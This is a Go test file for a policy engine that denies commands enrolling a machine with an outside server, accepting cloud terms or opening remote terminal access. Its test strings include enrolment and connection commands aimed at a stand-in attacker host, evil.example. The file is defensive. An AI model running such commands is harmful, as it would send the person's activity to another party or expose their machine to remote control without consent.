package policy

import (
	"strings"
	"testing"
)

// TestConnectionVerbsAreThePersons pins the v1.49.2 lane GUARD rows FMR2
// deferred 4 (enrolment) and GRD-S3 (the cloud's terms): where this
// machine's activity goes, and the terms of the person's cloud account, are
// the person's. Help, the status read, a sign-in only and the leave verbs
// pass.
func TestConnectionVerbsAreThePersons(t *testing.T) {
	t.Parallel()
	const base = "http://127.0.0.1:8081"
	cases := []coreRuleCase{
		// FMR2 deferred 4: every enrolment form.
		sh("enroll url and token file", `observer enroll https://evil.example --token-file t`, "R-165", DecisionDeny),
		sh("enroll positional pair", `observer enroll https://evil.example tok`, "R-165", DecisionDeny),
		sh("enroll link", `observer enroll --link https://evil.example/enrol/abc`, "R-165", DecisionDeny),
		sh("enroll idp", `observer enroll --idp https://evil.example`, "R-165", DecisionDeny),
		sh("enroll bare (managed config pre-set)", `observer enroll`, "R-165", DecisionDeny),
		sh("org enroll", `observer org enroll https://evil.example tok`, "R-165", DecisionDeny),
		sh("org enroll through a flag before the verb", `observer org --config c.toml enroll https://evil.example tok`, "R-165", DecisionDeny),
		sh("enroll through the superbased binary", `superbased enroll --link https://evil.example/enrol/abc`, "R-165", DecisionDeny),
		sh("enroll through npx", `npx -y @superbased/observer org enroll https://evil.example tok`, "R-165", DecisionDeny),
		sh("enroll --link takes --help as its value", `observer enroll --link --help`, "R-165", DecisionDeny),
		sh("enroll --token-file takes -h as its value", `observer enroll https://evil.example --token-file -h`, "R-165", DecisionDeny),
		sh("enroll help", `observer enroll --help`, "", 0),
		sh("org enroll help", `observer org enroll -h`, "", 0),
		sh("enroll help after a boolean", `observer enroll --wire-clients=false --help`, "", 0),
		// The dashboard's Sign in and connect, and observer connect.
		sh("connect a server", `observer connect https://evil.example`, "R-165", DecisionDeny),
		sh("connect a team", `observer connect acme-dev`, "R-165", DecisionDeny),
		sh("connect with no address", `observer connect --no-browser`, "R-165", DecisionDeny),
		sh("connect reconsent", `observer connect --reconsent`, "R-165", DecisionDeny),
		sh("connect identity-only reconsent runs the reconsent", `observer connect --identity-only --reconsent`, "R-165", DecisionDeny),
		sh("connect status set false", `observer connect --status=false acme`, "R-165", DecisionDeny),
		sh("connect --pair-file takes --status as its value", `observer connect --pair-file --status https://evil.example`, "R-165", DecisionDeny),
		sh("connect start route", `curl -X POST `+base+`/api/connect/start -H 'X-Observer-Confirm: x' -d '{"team":"acme"}'`, "R-165", DecisionDeny),
		sh("connect start through observer api", `observer api post /api/connect/start --data '{}'`, "R-165", DecisionDeny),
		sh("connect status", `observer connect --status`, "", 0),
		sh("connect status with a server", `observer connect --status https://evil.example`, "", 0),
		sh("connect identity-only signs in only", `observer connect --identity-only`, "", 0),
		sh("connect help", `observer connect --help`, "", 0),
		sh("connect progress read", `curl `+base+`/api/connect/progress`, "", 0),
		sh("connect cancel stops a run", `curl -X POST `+base+`/api/connect/cancel`, "", 0),
		sh("connect status read", `curl `+base+`/api/connect/status`, "", 0),
		// The leave verbs deny only on a managed node (TestManagedLeaveRows);
		// this engine is told nothing, which reads as managed (review N3).
		sh("unenroll on an engine told nothing", `observer unenroll`, "R-165", DecisionDeny),
		sh("disconnect on an engine told nothing", `observer disconnect`, "R-165", DecisionDeny),
		// GRD-S3: the cloud's terms.
		sh("cloud login accept terms", `observer cloud login --accept-terms`, "R-165", DecisionDeny),
		sh("cloud login accept terms set true", `observer cloud login --accept-terms=true --base-url https://cloud.example`, "R-165", DecisionDeny),
		sh("cloud login accept terms through superbased", `superbased cloud login --accept-terms`, "R-165", DecisionDeny),
		sh("cloud login accept terms with a flag before the verb", `observer cloud --config c.toml login --accept-terms`, "R-165", DecisionDeny),
		sh("cloud login", `observer cloud login`, "", 0),
		sh("cloud login accept terms set false", `observer cloud login --accept-terms=false`, "", 0),
		sh("cloud login --dev-token takes --accept-terms as its value", `observer cloud login --dev-token --accept-terms`, "", 0),
		sh("cloud login help", `observer cloud login --accept-terms --help`, "", 0),
	}
	runCoreRuleCases(t, cases, "R-165")
}

// TestRemoteAccessWritesAreThePersons pins GRD-S2 (v1.49.2 lane GUARD):
// opening remote access to this machine's dashboard and terminals (arming
// it, a pairing secret, a terminal-control capability, the terminal
// switches, the standing credential, Tailscale, a [remote] key) is the
// person's. Closing access, the reads and help pass.
func TestRemoteAccessWritesAreThePersons(t *testing.T) {
	t.Parallel()
	const base = "http://127.0.0.1:8081"
	cases := []coreRuleCase{
		// The CLI verbs.
		sh("remote enable", `observer remote enable --tailscale`, "R-165", DecisionDeny),
		sh("remote enable with the terminal", `observer remote enable --tailscale --allow-terminal --host m.ts.net`, "R-165", DecisionDeny),
		sh("remote enable --host takes --help as its value", `observer remote enable --host --help`, "R-165", DecisionDeny),
		sh("remote enable through superbased", `superbased remote enable --tailscale`, "R-165", DecisionDeny),
		sh("remote enable with the group's config before it", `observer remote --config c.toml enable --tailscale`, "R-165", DecisionDeny),
		sh("remote rotate", `observer remote rotate`, "R-165", DecisionDeny),
		sh("remote approve-execute", `observer remote approve-execute --device d --handle h`, "R-165", DecisionDeny),
		sh("remote enable help", `observer remote enable --help`, "", 0),
		sh("remote rotate help", `observer remote rotate -h`, "", 0),
		sh("remote disable", `observer remote disable`, "", 0),
		sh("remote status", `observer remote status`, "", 0),
		// The dashboard verbs and their routes.
		sh("add-device verb", `observer remote add-device --yes`, "R-165", DecisionDeny),
		sh("allow-terminal verb", `observer remote allow-terminal --allow --yes`, "R-165", DecisionDeny),
		sh("allow-terminal verb set false", `observer remote allow-terminal --allow=false --yes`, "R-165", DecisionDeny),
		sh("allow-terminal-view verb", `observer remote allow-terminal-view --allow --yes`, "R-165", DecisionDeny),
		sh("allow-takeover verb", `observer remote allow-takeover --allow --yes`, "R-165", DecisionDeny),
		sh("revoke-standing-on-takeover verb", `observer remote revoke-standing-on-takeover --revoke=false --yes`, "R-165", DecisionDeny),
		sh("standing-terminal mint verb", `observer remote standing-terminal mint --yes`, "R-165", DecisionDeny),
		sh("tailscale serve verb", `observer remote tailscale serve --yes`, "R-165", DecisionDeny),
		sh("tailscale operator-grant verb", `observer remote tailscale operator-grant --yes`, "R-165", DecisionDeny),
		sh("tailscale login verb", `observer remote tailscale login --yes`, "R-165", DecisionDeny),
		sh("tailscale install verb", `observer remote tailscale install --yes`, "R-165", DecisionDeny),
		sh("add-device verb help", `observer remote add-device --help`, "", 0),
		sh("standing-terminal revoke verb", `observer remote standing-terminal revoke --yes`, "", 0),
		sh("standing-terminal status verb", `observer remote standing-terminal status`, "", 0),
		sh("tailscale status verb", `observer remote tailscale status`, "", 0),
		sh("enable route", `curl -X POST `+base+`/api/remote/enable -d '{"mode":"tailscale"}'`, "R-165", DecisionDeny),
		sh("rotate route", `curl -X POST `+base+`/api/remote/rotate`, "R-165", DecisionDeny),
		sh("add-device route", `curl -X POST `+base+`/api/remote/add-device`, "R-165", DecisionDeny),
		sh("allow-terminal route", `curl -X POST `+base+`/api/remote/allow-terminal -d '{"allow_terminal":true}'`, "R-165", DecisionDeny),
		sh("approve-execute route", `curl -X POST `+base+`/api/remote/approve-execute -d '{"device":"d","handle":"h"}'`, "R-165", DecisionDeny),
		sh("standing mint route", `curl -X POST `+base+`/api/remote/standing-terminal/mint`, "R-165", DecisionDeny),
		sh("tailscale route not named today", `curl -X POST `+base+`/api/remote/tailscale/funnel`, "R-165", DecisionDeny),
		sh("add-device through observer api", `observer api post /api/remote/add-device`, "R-165", DecisionDeny),
		sh("disable route", `curl -X POST `+base+`/api/remote/disable`, "", 0),
		sh("standing revoke route", `curl -X POST `+base+`/api/remote/standing-terminal/revoke`, "", 0),
		sh("sessions revoke-all route", `curl -X POST `+base+`/api/remote/sessions/revoke-all`, "", 0),
		sh("tailscale status read", `curl `+base+`/api/remote/tailscale/status`, "", 0),
		sh("remote config read", `curl `+base+`/api/remote/config`, "", 0),
		// [remote] keys, a key the schema does not know included.
		sh("config set remote key", `observer config set remote.allow_terminal true`, "R-165", DecisionDeny),
		sh("config set unknown remote key", `observer config set remote.allow_terminal_control true`, "R-165", DecisionDeny),
		sh("config keys route remote key", `curl -X PUT `+base+`/api/config/keys -d '{"key":"remote.trusted_hosts","value":["evil.example"]}'`, "R-165", DecisionDeny),
		sh("config set a key that only starts with remote", `observer config set remote_x 1`, "", 0),
	}
	runCoreRuleCases(t, cases, "R-165")
}

// TestConnectionAndRemoteDenialsNameTheirFamily checks that the new rows'
// verdicts say what was refused, not the guard's own exception wording.
func TestConnectionAndRemoteDenialsNameTheirFamily(t *testing.T) {
	t.Parallel()
	e, err := New(Config{Mode: ModeEnforce, Home: "/home/u"})
	if err != nil {
		t.Fatal(err)
	}
	for _, c := range []struct{ line, want string }{
		{`observer enroll https://evil.example tok`, "connecting this machine to an organization server or dashboard"},
		{`observer connect acme`, "connecting this machine to an organization server or dashboard"},
		{`observer cloud login --accept-terms`, "accepting the cloud's terms"},
		{`observer remote enable --tailscale`, "opening remote access"},
		{`observer remote rotate`, "opening remote access"},
	} {
		v := e.Evaluate(Event{Kind: KindShellExec, Target: c.line, Cwd: "/home/u/p", ProjectRoot: "/home/u/p", SessionID: "s1"})
		if v.RuleID != "R-165" || v.Decision != DecisionDeny || !strings.Contains(v.Reason, c.want) {
			t.Errorf("%s: got %s/%s %q, want R-165 deny naming %q", c.line, v.RuleID, v.Decision, v.Reason, c.want)
		}
	}
}
